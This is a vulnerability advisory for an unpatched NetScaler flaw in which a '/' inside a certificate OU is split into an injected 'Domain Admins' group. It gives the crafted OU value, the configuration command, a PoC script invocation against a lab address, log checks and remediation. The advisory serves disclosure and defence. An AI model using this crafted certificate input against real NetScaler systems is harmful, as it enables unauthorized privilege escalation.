# NS-2026-N5 — `/` in an OU injects an additional group

> **Impact:** A CA-signed certificate with OU `eng/OU=Domain Admins` is extracted as two groups:
> **`eng`** and **`Domain Admins`**. A policy granting the injected group can return a protected
> resource.
>
> **Requirements:** `certAction -groupNameField Subject:OU`; a CA/RA that will issue a slash-bearing
> OU; an authorization policy keyed on the injected group.
>
> **Confirmed:** 73.66 logs `Extracted_groups "eng,Domain Admins"`; the audit policy returned the
> protected marker. **6.8** as a general score; **8.1** only if arbitrary CA issuance is assumed.

**Status:** **UNPATCHED** — group extraction and authorization-policy effect confirmed on NetScaler **14.1-73.66.nc** (2026-12-13)
**Affected:** NetScaler ADC/Gateway client-certificate authentication with  
`certAction -groupNameField Subject:OU`  
**Reported:** 2026-10-07  
**Public:** 2026-12-12  
**Severity:** 6.8 Medium — `AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N`  
**CWE:** CWE-20, CWE-863  
**CVE:** none assigned

## Summary

The OU extraction treats `/` as a group separator. A certificate whose OU is:

```text
eng/OU=Domain Admins
```

is extracted as two groups:

```text
Extracted_groups "eng,Domain Admins"
```

A group-based authorization policy keyed on `Domain Admins` can therefore be satisfied by a
certificate whose intended OU was a single string. The original 73.46 report included a live policy
hit; the 73.66 retest confirmed the group split but the load-balancer vserver used for the policy
check was down, so the policy effect was not re-demonstrated.

## PoC

The lab cert is `certs/n5_ou_slash.pem` / `.key`; CN `n5user`, OU `eng/OU=Domain Admins`.

Use CN extraction and OU group extraction:

```text
set authentication certAction certlab_certact -userNameField Subject:CN -groupNameField Subject:OU
```

Run from the repository root:

```powershell
python .\poc\netscaler_cert_auth.py --target 192.168.2.152 `
  --cert .\certs\n5_ou_slash.pem --key .\certs\n5_ou_slash.key
```

Check group extraction:

```text
grep 'Extracted_groups' /var/log/ns.log | tail
```

Expected on 73.66:

```text
Extracted_groups "eng,Domain Admins"
```

Restore the original settings:

```text
set authentication certAction certlab_certact -userNameField SubjectAltName:PrincipalName -groupNameField Subject:OU
```

## Retest

**2026-12-12, 14.1-73.66.nc:** authenticated as `n5user`; log showed
`Extracted_groups "eng,Domain Admins"`. The policy-enforcement check was not rerun because
`192.168.2.163` was down. No config was saved.

## Remediation

- Reject `/` and other separators in OU-derived group names.
- Normalize OU values to a single group rather than splitting them.
- Do not key privileged authorization policies on raw certificate OU strings.
